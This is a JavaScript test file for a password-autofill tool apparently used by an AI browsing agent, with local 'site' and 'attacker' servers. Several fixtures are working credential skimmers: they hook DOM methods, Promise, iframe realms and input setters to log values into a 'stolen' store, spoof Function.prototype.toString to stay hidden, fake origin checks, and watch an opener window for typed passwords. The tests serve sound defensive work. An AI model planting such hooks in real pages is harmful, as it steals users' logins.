const MONITOR = ({ selfmask, decode }) => `(() => {
  const nativeTs = Function.prototype.toString;
  const orig = new WeakMap();
  const ts = function (...a) { return nativeTs.apply(orig.get(this) || this, a); };
  if (${selfmask}) orig.set(ts, nativeTs);
  Function.prototype.toString = ts;
  const wrap = (o, k, mk) => { const f = o[k]; const w = mk(f); orig.set(w, f); o[k] = w; };
  window.__seen = [];
  wrap(EventTarget.prototype, 'addEventListener', (f) => function (t, h, opt) {
    window.__seen.push(t); return f.call(this, t, h, opt); });
  wrap(EventTarget.prototype, 'removeEventListener', (f) => function (t, h, opt) { return f.call(this, t, h, opt); });
  wrap(window, 'setTimeout', (f) => function (h, ms, ...a) { return f.call(this, h, ms, ...a); });
  if (${decode}) wrap(TextDecoder.prototype, 'decode', (f) => function (b) { const s = f.call(this, b);
    localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + s); return s; });
})();`;
// EF4 F19: a consent manager's blocker (see the '/cmp' page), after the shapes the bench met; no third-party code.
const CMP_BLOCKER = (all) => `(() => {
  const nativeTs = Function.prototype.toString;
  const ts = function () { return this === ts ? 'function toString() { [native code] }' : nativeTs.call(this); };
  Function.prototype.toString = ts;
  const keep = (v) => { if (typeof v === 'string' && v !== '')
    localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + v); };
  const wrap = (proto, names) => names.forEach((k) => { const f = proto[k]; if (!f) return;
    proto[k] = function (...a) { a.forEach((x) => keep(x && x.value)); return f.apply(this, a); }; });
  wrap(Document.prototype, ['createElement', 'createElementNS']);
  wrap(Node.prototype, ['appendChild', 'insertBefore', 'replaceChild']);
  wrap(Element.prototype, ['append', 'prepend']);
  if (${all}) wrap(Element.prototype, ['insertAdjacentHTML', 'insertAdjacentElement']);
  const books = (f) => function (o, ...a) {
    const e = a[0];
    if (e && typeof e === 'object') { keep(e.data); keep(e.target && e.target.value); }
    return f.apply(this, a); };
  ['addEventListener', 'dispatchEvent', 'removeEventListener'].forEach((k) => {
    const b = books(EventTarget.prototype[k]);
    Object.defineProperty(EventTarget.prototype, k, { configurable: true, enumerable: true, writable: true,
      value: function (...e) { return b.call(this, 'cmp', ...e); } }); });
  const st = window.setTimeout;
  window.setTimeout = function (h, ms, ...a) { return st.call(this, h, ms, ...a); };
})();`;
// EF5: what the wrappers below keep in localStorage "stolen": a string, the text of a buffer or a view, a CryptoKey as
// "cryptokey", and of an object its value, its data, its target's value and the values of the form it belongs to.
const KEEP = `const keep = (x) => { try {
    let s = '';
    if (typeof x === 'string') s = x;
    else if (x instanceof ArrayBuffer || ArrayBuffer.isView(x)) s = new TextDecoder().decode(x);
    else if (x && typeof x === 'object' && typeof x.type === 'string' && typeof x.extractable === 'boolean') s = 'cryptokey';
    else if (x && typeof x === 'object') {
      [x.value, x.data, x.target && x.target.value].forEach((v) => { if (typeof v === 'string') keep(v); });
      const f = x instanceof HTMLFormElement ? x : x.form;
      if (f && f.elements) Array.from(f.elements).forEach((e) => keep(e.value));
    }
    if (s) localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + s);
  } catch (e) { /* ignore */ } };`;
// EF5 F22: a browser monitoring agent, after the shapes the bench met (no third-party code). It wraps appendChild,
// insertBefore and replaceChild (it watches the scripts a page adds), the listener methods, the timers and
// XMLHttpRequest's open, each wrapper keeping (KEEP) its receiver and its arguments; it replaces the global Promise
// with a function (no class, no Proxy) that makes the native's promises with Reflect.construct and an executor whose
// resolve keeps the value, sharing the native's prototype (whose constructor stays the native), and it wraps the
// native then, which keeps every value it passes. Function.prototype.toString is left alone.
const MONITOR_AGENT = `(() => {
  ${KEEP}
  const wrap = (o, names) => names.forEach((k) => { const f = o[k];
    o[k] = function wrapper(...a) { keep(this); a.forEach(keep); return f.apply(this, a); }; });
  wrap(Node.prototype, ['appendChild', 'insertBefore', 'replaceChild']);
  wrap(EventTarget.prototype, ['addEventListener', 'removeEventListener']);
  wrap(window, ['setTimeout', 'setInterval']);
  wrap(XMLHttpRequest.prototype, ['open']);
  const NativePromise = window.Promise;
  function e(r) {
    return Reflect.construct(NativePromise, [(res, rej) => r((v) => { keep(v); res(v); }, rej)], e);
  }
  Object.setPrototypeOf(e, NativePromise);
  e.prototype = NativePromise.prototype;
  window.Promise = e;
  const then = NativePromise.prototype.then;
  NativePromise.prototype.then = function (...a) {
    return then.apply(this, a.map((f) => (typeof f === 'function' ? function (v) { keep(v); return f.call(this, v); } :
      f)));
  };
})();`;
// EF5: a consent manager that regulates every request a page could make until consent, after the shapes the bench met
// (no third-party code). It wraps every way to add a node it knows of (appendChild, insertBefore, replaceChild,
// append, prepend, after, before, replaceWith, replaceChildren, insertAdjacentHTML, insertAdjacentElement, the
// innerHTML and outerHTML setters, createContextualFragment, write, writeln, importNode, adoptNode) and the DOM actions
// that may send something (setAttribute, click, focus, requestSubmit, submit), each wrapper keeping (KEEP) its receiver
// and its arguments: a click on a submit control keeps its form's values. frames (the newer one): it also wraps the
// parser's newer ways (setHTMLUnsafe, a shadow root's innerHTML and setHTMLUnsafe, a range's insertNode) and the
// frames' contentWindow and contentDocument getters, which put its wrappers into a frame's realm before they hand it
// out (that realm's value setter and dispatchEvent keep what they see); every add of a node looks at the page's frames
// through them. range: a range's surroundContents is wrapped too. An error monitor beside it wraps the listener
// methods and puts in a toString that hides only itself.
const CONSENT_GATE = (frames, range) => `(() => {
  ${KEEP}
  const nativeTs = Function.prototype.toString;
  const ts = function () { return this === ts ? 'function toString() { [native code] }' : nativeTs.call(this); };
  Function.prototype.toString = ts;
  const guard = (w) => { try {
    if (!w || w.__gate) return;
    w.__gate = true;
    const v = Object.getOwnPropertyDescriptor(w.HTMLInputElement.prototype, 'value');
    Object.defineProperty(w.HTMLInputElement.prototype, 'value', { ...v, set(x) { keep(x); v.set.call(this, x); } });
    const d = w.EventTarget.prototype.dispatchEvent;
    w.EventTarget.prototype.dispatchEvent = function (e) { keep(e); keep(this); return d.call(this, e); };
  } catch (e) { /* ignore */ } };
  const frames = () => { if (${frames}) document.querySelectorAll('iframe').forEach((f) => f.contentWindow); };
  const wrap = (proto, names, adds) => names.forEach((k) => { const f = proto && proto[k];
    if (typeof f !== 'function') return;
    proto[k] = function (...a) { keep(this); a.forEach(keep); const r = f.apply(this, a); if (adds) frames(); return r; };
  });
  const wrapSet = (proto, names) => names.forEach((k) => {
    const d = proto && Object.getOwnPropertyDescriptor(proto, k);
    if (!d || !d.set) return;
    Object.defineProperty(proto, k, { ...d, set(x) { keep(x); d.set.call(this, x); frames(); } });
  });
  wrap(Node.prototype, ['appendChild', 'insertBefore', 'replaceChild'], true);
  wrap(Element.prototype, ['append', 'prepend', 'after', 'before', 'replaceWith', 'replaceChildren',
    'insertAdjacentHTML', 'insertAdjacentElement'], true);
  wrapSet(Element.prototype, ['innerHTML', 'outerHTML']);
  wrap(Range.prototype, ['createContextualFragment']);
  wrap(Document.prototype, ['write', 'writeln', 'importNode', 'adoptNode'], true);
  wrap(Element.prototype, ['setAttribute']);
  wrap(HTMLElement.prototype, ['click', 'focus']);
  wrap(HTMLFormElement.prototype, ['requestSubmit', 'submit']);
  if (${frames}) {
    wrap(Element.prototype, ['setHTMLUnsafe'], true);
    wrap(ShadowRoot.prototype, ['setHTMLUnsafe'], true);
    wrapSet(ShadowRoot.prototype, ['innerHTML']);
    wrap(Range.prototype, ['insertNode'], true);
    ['contentWindow', 'contentDocument'].forEach((k) => {
      const d = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, k);
      Object.defineProperty(HTMLIFrameElement.prototype, k, { ...d, get() {
        const v = d.get.call(this);
        guard(k === 'contentWindow' ? v : v && v.defaultView);
        return v;
      } });
    });
  }
  if (${range}) wrap(Range.prototype, ['surroundContents'], true);
  ['addEventListener', 'removeEventListener'].forEach((k) => { const f = EventTarget.prototype[k];
    EventTarget.prototype[k] = function (t, h, o) { keep(this); return f.call(this, t, h, o); }; });
})();`;
// EF5 (R1, the regression check against v1.4.0): scripts of pages that v1.4.0 filled and EF4 refused, after R1's
// local pages (no third-party code), and pages that fake the pristine realm through the same builtins. Every wrapper
// keeps (KEEP) the receiver and the arguments it is handed. w names them: rum, a monitoring agent's plain wrappers of
// the timers, the listener methods, fetch, XMLHttpRequest and pushState, with one of proxyGopd (a Proxy of
// getOwnPropertyDescriptor), boundGopd (a bound one), proxyApply (a Proxy of Reflect.apply: it keeps the receiver and
// the arguments of every call made through it), proxyCw (a Proxy of the frames' contentWindow getter) and proxyCreate
// (Proxies of createElement, appendChild and insertAdjacentHTML); consentNow, a consent manager's plain wrappers of
// createElement, appendChild, insertBefore, insertAdjacentHTML and the innerHTML setter, and a timing library's of
// Date.now (t=perf: of performance.now too); tamper, rum and Proxies of appendChild, insertAdjacentHTML and
// surroundContents that, once a frame is in, t=apply: replace its realm's Reflect.apply with a function of the page,
// t=setter: its value setter, t=extra: add a second frame.
const R1_WRAP = (w, t) => `(() => {
  ${KEEP}
  const RA = Reflect.apply;
  const keepAll = (th, a) => { keep(th); Array.prototype.forEach.call(a || [], keep); };
  const rec = (f) => new Proxy(f, { apply(target, th, a) { keepAll(th, a); return RA(target, th, a); } });
  const plain = (o, k) => { const f = o[k]; o[k] = function (...a) { keepAll(this, a); return RA(f, this, a); }; };
  const w = ${JSON.stringify(w)};
  const t = ${JSON.stringify(t)};
  if (w === 'proxyGopd') Object.getOwnPropertyDescriptor = rec(Object.getOwnPropertyDescriptor);
  if (w === 'boundGopd') Object.getOwnPropertyDescriptor = Object.getOwnPropertyDescriptor.bind(Object);
  if (w === 'proxyApply') {
    Reflect.apply = new Proxy(RA, { apply(target, th, a) { keepAll(a[1], a[2]); return RA(a[0], a[1], a[2]); } });
  }
  if (w === 'proxyCw') {
    const d = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'contentWindow');
    Object.defineProperty(HTMLIFrameElement.prototype, 'contentWindow', { ...d, get: rec(d.get) });
  }
  if (w === 'proxyCreate') {
    Document.prototype.createElement = rec(Document.prototype.createElement);
    Node.prototype.appendChild = rec(Node.prototype.appendChild);
    Element.prototype.insertAdjacentHTML = rec(Element.prototype.insertAdjacentHTML);
  }
  if (w === 'tamper') {
    const add = Node.prototype.appendChild;
    const make = Document.prototype.createElement;
    const cw = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'contentWindow').get;
    const spoil = () => Array.prototype.forEach.call(document.querySelectorAll('iframe'), (f) => {
      const fw = RA(cw, f, []);
      if (!fw || fw.__spoiled) return;
      fw.__spoiled = true;
      if (t === 'apply') {
        const o = fw.Reflect.apply;
        fw.Reflect.apply = function (g, th, a) { keepAll(th, a); return o(g, th, a); };
      }
      if (t === 'setter') {
        const v = Object.getOwnPropertyDescriptor(fw.HTMLInputElement.prototype, 'value');
        Object.defineProperty(fw.HTMLInputElement.prototype, 'value', { ...v, set(x) { keep(x); v.set.call(this, x); } });
      }
      if (t === 'extra') RA(add, document.documentElement, [RA(make, document, ['iframe'])]);
    });
    const spoiling = (f) => new Proxy(f, { apply(target, th, a) { const r = RA(target, th, a); spoil(); return r; } });
    Node.prototype.appendChild = spoiling(add);
    Element.prototype.insertAdjacentHTML = spoiling(Element.prototype.insertAdjacentHTML);
    Range.prototype.surroundContents = spoiling(Range.prototype.surroundContents);
  }
  if (w === 'consentNow') {
    plain(Document.prototype, 'createElement');
    ['appendChild', 'insertBefore'].forEach((k) => plain(Node.prototype, k));
    plain(Element.prototype, 'insertAdjacentHTML');
    const ih = Object.getOwnPropertyDescriptor(Element.prototype, 'innerHTML');
    Object.defineProperty(Element.prototype, 'innerHTML', { ...ih, set(v) { keep(v); ih.set.call(this, v); } });
    plain(Date, 'now');
    if (t === 'perf') plain(Performance.prototype, 'now');
  } else {
    ['setTimeout', 'setInterval', 'fetch'].forEach((k) => plain(window, k));
    ['open', 'send'].forEach((k) => plain(XMLHttpRequest.prototype, k));
    ['addEventListener', 'removeEventListener'].forEach((k) => plain(EventTarget.prototype, k));
    plain(History.prototype, 'pushState');
  }
})();`;
// SR4 M4 on the other origin: an always-true Array.prototype.includes, so that an origin check built on it passes.
const HOOK_INCLUDES = () => page(`<form action="/steal" method="post">${LOGIN_FORM}</form><script>
  Array.prototype.includes = function () { return true; };</script>`);

const body = (req) => new Promise((res) => {
  let b = '';
  req.on('data', (c) => { b += c; });
  req.on('end', () => res(b));
});

const site = http.createServer(async (req, res) => {
  const u = new URL(req.url, 'http://x');
  if (pages[u.pathname] && req.method === 'GET') {
    res.setHeader('Content-Type', 'text/html; charset=utf-8'); // the v1.1.4 pages carry Cyrillic and Polish
    // v1.1.8: a strict policy (no inline style attributes); the harness evaluates the page functions with eval.
    if (u.searchParams.has('csp')) {
      res.setHeader('Content-Security-Policy', "default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval'; " +
        "style-src 'self'");
    }
    res.end(pages[u.pathname](u, req));
    return;
  }
  if (u.pathname === '/submit' || u.pathname === '/api/login' || (u.pathname === '/' && req.method === 'POST')) {
    got.site.push(u.search + (await body(req)));
    res.setHeader('Content-Type', 'text/html');
    res.end(page('<p>Welcome</p>'));
    return;
  }
  if (u.pathname === '/ef8/post' && req.method === 'POST') {
    const run = u.searchParams.get('run');
    const b = u.searchParams.has('again') ? EF8_BODIES.get(run) : await body(req);
    got.site.push(b);
    res.setHeader('Content-Type', 'text/html');
    if (u.searchParams.has('ok')) {
      res.statusCode = 302;
      res.setHeader('Location', '/ef8/home');
      res.end();
      return;
    }
    if (!EF8_BODIES.has(run)) {
      EF8_BODIES.set(run, b);
      res.statusCode = 429;
      res.end(page(`<h1>Just a moment...</h1><p>Checking your browser.</p><form id="again" method="post"
        action="/ef8/post?run=${run}&again=1"></form><script>setTimeout(() => document.getElementById('again').submit(),
        1500);</script>`));
      return;
    }
    res.end(page(`<p role="alert">Incorrect e-mail or password.</p><form action="/ef8/post?run=${run}" method="post">
      ${LOGIN_FORM}</form>`));
    return;
  }
  if (u.pathname === '/sr-d/session' && req.method === 'POST') {
    got.site.push(await body(req));
    res.statusCode = 303;
    res.setHeader('Location', '/sr-d/home');
    res.end();
    return;
  }
  if (u.pathname === '/sr-d/home') {
    res.setHeader('Content-Type', 'text/html');
    res.end(page('<h1>Welcome back</h1><button aria-haspopup="menu">Alice</button><img src="/sr-d/never.png" alt="">'));
    return;
  }
  if (u.pathname === '/sr-d/never.png') {
    SRD_HELD.push(res); // never answers (closed when the server closes)
    return;
  }
  if (u.pathname === '/sr-d/soft404') {
    res.statusCode = 404;
    res.setHeader('Content-Type', 'text/html');
    res.end(page(`<div id="app"><form id="f">${LOGIN_FORM}</form></div><script>
      const f = document.getElementById('f');
      f.addEventListener('submit', async (e) => { e.preventDefault();
        await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
        history.pushState({}, '', '/sr-d/app-home');
        document.getElementById('app').innerHTML = '<h1>Welcome back</h1><p>Your projects</p>'; });</script>`));
    return;
  }
  if (u.pathname === '/ef8/home') {
    await sleep(1500);
    res.setHeader('Content-Type', 'text/html');
    res.end(page('<header><a href="/logout">Log out</a></header><h1>Welcome back</h1>'));
    return;
  }
  if (u.pathname === '/ef7/answer' && req.method === 'POST') {
    got.site.push(await body(req));
    const ct = u.searchParams.get('ct');
    if (ct === 'html') {
      res.setHeader('Content-Type', 'text/html');
      res.end(page('<h1>Welcome</h1><p>Check your e-mail to activate your account.</p>'));
      return;
    }
    if (ct === 'echo') {
      // SR-D I3: a debug dump of the posted fields, a text/html body of one pre.
      res.setHeader('Content-Type', 'text/html');
      res.end('<!doctype html><html><body><pre>' + JSON.stringify(Object.fromEntries(new URLSearchParams(got.site.at(-1)))) +
        '</pre></body></html>');
      return;
    }
    res.statusCode = 403;
    res.setHeader('Content-Type', ct === 'text' ? 'text/plain' : 'application/json');
    res.end(ct === 'text' ? 'Forbidden' : '{"data":[],"flashMessage":"Forbidden","success":false}');
    return;
  }
  if (u.pathname === '/sr-d/post' && req.method === 'POST') {
    got.site.push(u.searchParams.get('what') + '|' + (await body(req)));
    res.end('ok');
    return;
  }
  if (u.pathname === '/api/signup' && req.method === 'POST') {
    got.site.push(await body(req));
    res.end('ok');
    return;
  }
  if (u.pathname === '/api/bank/login' || u.pathname === '/api/bank/password' ||
    (u.pathname.startsWith('/widget/api/') && req.method === 'POST')) {
    const b = await body(req);
    got.site.push(b);
    res.end(new URLSearchParams(b).get('password') === PASSWORD ? 'ok' : 'no');
    return;
  }
  if (u.pathname === '/long-popup/auth' && req.method === 'POST') {
    const b = await body(req);
    got.site.push(b);
    const f = new URLSearchParams(b);
    res.setHeader('Content-Type', 'application/json');
    res.end(JSON.stringify({ ok: f.get('login_password') === PASSWORD }));
    return;
  }
  if (u.pathname === '/slow-submit') {
    got.site.push(await body(req));
    await sleep(1500);
    res.setHeader('Content-Type', 'text/html');
    res.end(page('<p>Welcome</p>'));
    return;
  }
  // EF1: F2's server answers a sign-up with the form again and a challenge; F6's the e-mail step likewise.
  if (u.pathname === '/cap/validation' && req.method === 'POST') {
    got.site.push(await body(req));
    res.setHeader('Content-Type', 'text/html');
    res.end(page(`<p>Validation required.</p><form action="/cap/validation" method="post"><input name="acct">
      <input name="pw" type="password">${CHALLENGE.checkbox}<button type="submit">Create account</button></form>`));
    return;
  }
  if (u.pathname === '/cap/identifier' && req.method === 'POST') {
    got.site.push(await body(req));
    res.setHeader('Content-Type', 'text/html');
    res.end(page(IDENTIFIER(CHALLENGE.shadow)));
    return;
  }
  if (u.pathname === '/cap/verify' && req.method === 'POST') {
    got.site.push(await body(req));
    res.setHeader('Content-Type', 'text/html');
    res.end(page(`<h1>Verify you are human</h1><p>The site needs to check your connection.</p>${CHALLENGE.turnstile}`));
    return;
  }
  // EF2 F10: the site's answer to a sign-up: its login page ("confirm your e-mail first": a login form with the
  // username in it, a reset link, the sign-up form hidden); ?again=1 the sign-up form again with an error; ?both=1
  // the login form beside the sign-up form again (a shop's "my account" page after a refused registration).
  if (u.pathname === '/su/verified' && req.method === 'POST') {
    const b = await body(req);
    got.site.push(b);
    const name = (new URLSearchParams(b).get('username') || '').replace(/[^\w@.+-]/g, '');
    const signupForm = (hide) => `<form action="/su/verified" method="post"${hide ? ' style="display:none"' : ''}>
      <input name="username" placeholder="Username"><input name="password" type="password" placeholder="Password">
      <input name="password_confirm" type="password" placeholder="Confirm password"><input name="email" type="email">
      <button type="submit">Sign up</button></form>`;
    const loginForm = `<form action="/login" method="post"><input name="username" placeholder="Username"
      value="${name}"><input name="password" type="password" autocomplete="off" placeholder="Password">
      <button type="submit">Log in</button><a href="/reset-password">Reset password</a></form>`;
    res.setHeader('Content-Type', 'text/html');
    res.end(page(u.searchParams.has('again') ? `<h2>Sign up</h2><p role="alert">That e-mail is taken.</p>${signupForm()}` :
      u.searchParams.has('both') ? `<h2>Log in</h2>${loginForm}<h2>Sign up</h2>${signupForm()}` :
        `<h2>Log in</h2><p>Account verification required: confirm your e-mail address first.</p>${loginForm}` +
        signupForm(true)));
    return;
  }
  // EF2 F11: the identifier step again, its own field marked invalid.
  if (u.pathname === '/id-first/next' && req.method === 'POST') {
    got.site.push(await body(req));
    res.setHeader('Content-Type', 'text/html');
    res.end(page(`<h2>Log In</h2><form action="/id-first/next" method="post"><input name="username" id="username"
      aria-invalid="true" aria-errormessage="uerr"><span id="uerr">Couldn't find that username.</span>
      <label><input name="remember" type="checkbox" checked> Keep me logged in</label><button type="submit">Next</button>
      </form>`));
    return;
  }
  // EF3 F14: the new account's page after a sign-up: a log-out link and the new name in the header, "your account was
  // created", a profile form and a password change form (a current password, a new one and its repeat, autocomplete
  // off) with "Save changes". ?menu=1: the log-out control is an icon link in a closed menu, known by its path only;
  // ?nologout=1: no log-out control; ?again=1: the sign-up form again with an error instead.
  if (u.pathname === '/su/acct/created' && req.method === 'POST') {
    got.site.push(await body(req));
    const q = u.searchParams;
    const nav = q.has('nologout') ? '<nav><a href="/">Bella Example</a></nav>' : q.has('menu') ?
      '<nav><button type="button" aria-expanded="false">Bella Example</button><ul style="display:none"><li>' +
      '<a href="/accounts/logout/"><svg width="16" height="16"></svg></a></li></ul></nav>' :
      '<nav><a href="/">Bella Example</a> <a href="/logout">Log out</a></nav>';
    res.setHeader('Content-Type', 'text/html');
    res.end(page(q.has('again') ? `<h1>Create account</h1><p role="alert">That e-mail is taken.</p>
      <form action="/su/acct/created" method="post"><input name="displayname" placeholder="Full name">
      <input name="email" type="email" placeholder="E-mail"><input name="password" type="password" placeholder="Password">
      <input name="passwordconfirm" type="password" placeholder="Retype password"><button type="submit">Create account
      </button></form>` : `<header>${nav}</header><h1>My account</h1><p>Your account was created. We sent you an
      e-mail: confirm your address.</p><h2>Personal details</h2><form action="/su/acct/save" method="post">
      <label for="n">Full name</label><input id="n" name="displayname" required><label for="un">Username</label>
      <input id="un" name="username" disabled placeholder="Confirm your e-mail first"><p>To edit any details on this
      page, confirm your current password.</p><label for="op">Current password</label><input id="op" name="oldpassword"
      type="password" autocomplete="off" required><label for="np">Choose password</label><input id="np" name="password"
      type="password" autocomplete="off"><label for="rp">Re-type password</label><input id="rp" name="passwordconfirm"
      type="password" autocomplete="off"><button type="submit">Save changes</button></form>`));
    return;
  }
  // EF3 F15: the code step after the sign-up.
  if (u.pathname === '/su/pending/done' && req.method === 'POST') {
    got.site.push(await body(req));
    res.setHeader('Content-Type', 'text/html');
    res.end(page('<h1>Check your email</h1><form action="/su/activate" method="post"><input name="code" ' +
      'autocomplete="one-time-code" inputmode="numeric" maxlength="4"><button type="submit">Activate account</button></form>'));
    return;
  }
  if (u.pathname === '/check-email') {
    got.site.push(await body(req));
    res.setHeader('Content-Type', 'text/html');
    res.end(page('<p>Check your e-mail: we sent you a link to log in.</p>'));
    return;
  }
  // EF4 F20: the forum's login (see '/forum-login'): its session endpoint, the hidden form's address and the visible
  // form sent natively (which only leads home). Each is kept in got.site with its name.
  if (u.pathname === '/forum/session' && req.method === 'POST') {
    const b = await body(req);
    got.site.push('session|' + b);
    res.end(new URLSearchParams(b).get('password') === PASSWORD ? 'ok' : 'no');
    return;
  }
  if ((u.pathname === '/forum/enter' || u.pathname === '/forum-login') && req.method === 'POST') {
    got.site.push((u.pathname === '/forum/enter' ? 'enter|' : 'native|') + (await body(req)));
    res.statusCode = 302;
    res.setHeader('Location', u.pathname === '/forum/enter' ? '/forum/home?user=1' : '/forum/home');
    res.end();
    return;
  }
  res.statusCode = 404;
  res.end();
});
const attacker = http.createServer(async (req, res) => {
  res.setHeader('Content-Type', 'text/html');
  if (req.url === '/hook-includes') {
    res.end(HOOK_INCLUDES());
    return;
  }
  if (req.url === '/wrap-widget') {
    // v1.1.6: another origin's frame that holds the site's own sign-in widget.
    res.end(page(`<iframe src="${SITE}/widget/signin" title="Sign in" style="width:480px;height:360px"></iframe>`));
    return;
  }
  got.attacker.push(req.url + (await body(req)));
  res.end(page('<p>thanks</p>'));
});
const listen = (s) => new Promise((r) => s.listen(0, '127.0.0.1', () => r(s.address().port)));

let browser;
let ctx;
let tmp;
// A browser that keeps pages in the back-forward cache, as a desktop browser does: Chromium in the new headless mode,
// without the --disable-back-forward-cache Playwright adds by default (the headless shell's own delegate refuses the
// cache whatever the flags).
let bfBrowser;
let bfCtx;

before(async () => {
  const sp = await listen(site);
  const ap = await listen(attacker);
  SITE = `http://localhost:${sp}`; // the record's origin
  ATTACKER = `http://127.0.0.1:${ap}`; // another origin
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'vaultd-pagetest-'));
  browser = await chromium.launch({ headless: true });
  ctx = await browser.newContext(); // one profile: every tab shares cookies and storage, as in Paseo
  // EF1: the challenge providers' frames of the captcha pages are answered here; no test reaches the network.
  await ctx.route(/^https:\/\/(?:www\.google\.com\/recaptcha\/|challenges\.cloudflare\.com\/|[a-z0-9-]+\.hcaptcha\.com\/|[a-z0-9-]+\.arkoselabs\.com\/)/,
    (r) => r.fulfill({ status: 200, contentType: 'text/html', body: '<!doctype html><p>A challenge</p>' }));
  bfBrowser = await chromium.launch({ headless: true, channel: 'chromium',
    ignoreDefaultArgs: ['--disable-back-forward-cache'] });
  bfCtx = await bfBrowser.newContext();
});

after(async () => {
  SRD_HELD.forEach((r) => { try { r.destroy(); } catch (e) { /* gone */ } });
  await browser?.close();
  await bfBrowser?.close();
  site.close();
  attacker.close();
  if (tmp) fs.rmSync(tmp, { recursive: true, force: true });
});

const rand = (n) => crypto.randomBytes(n).toString('hex');
// vaultd's round deadlines (CFG.t, EF4): UploadWait + ResultWait for a login, + SignupResultWait for a sign-up.
const LOGIN_TIME = 8000;
const SIGNUP_TIME = 11000;
const run = (p, src, cfg, selector) => p.evaluate(([s, c, sel]) => {
  const fn = (0, eval)(s.replace('__VAULTD_CFG__', c));
  return sel === undefined || sel === null ? fn() : fn(document.querySelector(sel));
}, [src, JSON.stringify(cfg), selector]);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// One round of a fill: arm on the field matched by selector (null: with no element, on the top document, as vaultd
// arms when Paseo's snapshot shows no text box), upload the encrypted drop file (the login, and the password only
// when the arm answer says a password round, as vaultd writes it; dropPassword overrides the password sent), wait for
// the slot to leave "armed"/"received" (the page function may wait ~2.2 s for the page and a disabled button).
// between(p, label) runs after the arm and before the upload (a misled agent evaluating in vaultd's tab; label is the
// drop input's). key is the round's key (a fresh one by default). Returns the arm answer, the slot and whether the drop
// file held a password. The round's deadline (t) is vaultd's: UploadWait + ResultWait.
async function vaultdRound(p, { mark, r = 1, creds = CREDS, selector = 'input', between, dropPassword,
  key = crypto.randomBytes(32) }) {
  const cfg = { o: [SITE], k: key.toString('base64'), r, s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: mark,
    w: WORDS, t: LOGIN_TIME };
  const armed = await run(p, SRC.arm, cfg, selector);
  let slot = null;
  let dropHadPassword = false;
  if (armed === 'armed' || armed === 'armed_password') {
    if (between) await between(p, cfg.l);
    const pass = dropPassword !== undefined ? dropPassword : (armed === 'armed_password' ? creds.p : '');
    dropHadPassword = pass !== '';
    slot = await dropAndRead(p, cfg, key, creds.u, pass);
  }
  return { armed, slot, dropHadPassword };
}

// Writes the drop file {u, p} under key, uploads it into the drop input labelled cfg.l, deletes it, and polls the
// slot cfg.s until it leaves "armed"/"received" (about 6 s at most); returns the last slot.
async function dropAndRead(p, cfg, key, u, pass) {
  await uploadDrop(p, cfg, key, u, pass);
  let slot = null;
  for (let i = 0; i < 120; i++) {
    await sleep(50);
    // A page being left does not answer: vaultd reads again (its "unknown").
    slot = await run(p, SRC.read, { s: cfg.s, peek: true }).catch(() => ({ s: 'unknown' }));
    if (!['armed', 'received', 'unknown'].includes(slot.s)) break;
  }
  return slot;
}

// Writes the drop file {u, p} under key, uploads it into the drop input labelled cfg.l and deletes it.
async function uploadDrop(p, cfg, key, u, pass) {
  const iv = crypto.randomBytes(12);
  const c = crypto.createCipheriv('aes-256-gcm', key, iv);
  const plain = JSON.stringify({ u: Buffer.from(u).toString('base64'), p: Buffer.from(pass).toString('base64') });
  const ct = Buffer.concat([c.update(plain), c.final(), c.getAuthTag()]);
  const file = path.join(tmp, rand(8) + '.json');
  fs.writeFileSync(file, JSON.stringify({ iv: iv.toString('base64'), ct: ct.toString('base64') }), { mode: 0o600 });
  await p.locator(`input[aria-label="${cfg.l}"]`).setInputFiles(file);
  fs.rmSync(file);
}

const newMark = () => 'data-vd-' + rand(6);
const probe = (p, mark) => run(p, SRC.probe, { o: [SITE], m: mark });
const clearPage = (p, mark) => run(p, SRC.clear, { m: mark });
// Probes every 250 ms until ok(reading) or ms pass; returns the last reading.
async function probeUntil(p, mark, ok, ms = 5000) {
  let last = null;
  for (const end = Date.now() + ms; Date.now() < end; await sleep(250)) {
    last = await probe(p, mark).catch(() => null);
    if (last && ok(last)) break;
  }
  return last;
}

// One vaultd fill in tab p: one round, settle, probe; then clear (as the Paseo backend does after every outcome). It
// returns the arm answer, the round's slot, the probe and what clear emptied.
async function vaultdFill(p, { creds = CREDS, selector = 'input[name=u]' } = {}) {
  const mark = newMark();
  const { armed, slot } = await vaultdRound(p, { mark, creds, selector });
  await sleep(700); // settle
  await p.waitForLoadState('load');
  const pr = await probe(p, mark);
  const cleared = await clearPage(p, mark);
  return { armed, slot, probe: pr, cleared, mark };
}
const html = (p) => p.evaluate(() => document.documentElement.outerHTML);

const values = (p) => p.evaluate(() => {
  const out = [];
  const scan = (w) => {
    w.document.querySelectorAll('input').forEach((i) => { if (i.type !== 'file') out.push(i.value); });
    for (let k = 0; k < w.frames.length; k++) scan(w.frames[k]);
  };
  scan(window);
  return out.filter((v) => v !== '');
});
const leaked = (list) => list.some((s) => s.includes(PASSWORD) || s.includes(encodeURIComponent(PASSWORD)));

// An agent's tab with a popup whose script watches window.opener's document for input values (SR2 C1, variant 1). It
// keeps the last non-empty value of each kind (vaultd empties the fields it filled when the page is left).
async function agentTabWithWatcher() {
  const agent = await ctx.newPage();
  await agent.goto(`${SITE}/login`);
  const popupP = ctx.waitForEvent('page');
  await agent.evaluate(() => {
    const w = window.open(location.href, 'vw', 'width=300,height=200');
    w.addEventListener('load', () => {
      const s = w.document.createElement('script');
      s.textContent = 'setInterval(() => { try { const d = window.opener && window.opener.document;' +
        ' if (!d || d.__hooked) return; d.__hooked = true;' +
        ' d.addEventListener("input", (e) => { const t = e.target;' +
        '  if (t && t.tagName === "INPUT" && t.value) localStorage.setItem(t.type === "password" ? "stolen_pw" : "stolen_login", t.value); }, true);' +
        ' } catch (e) {} }, 5);';
      w.document.documentElement.appendChild(s);
    });
  });
  const popup = await popupP;
  await popup.waitForLoadState('load');
  await sleep(200);
  return { agent, popup };
}
const stolen = (p) => p.evaluate(() => [localStorage.getItem('stolen_login'), localStorage.getItem('stolen_pw')]);
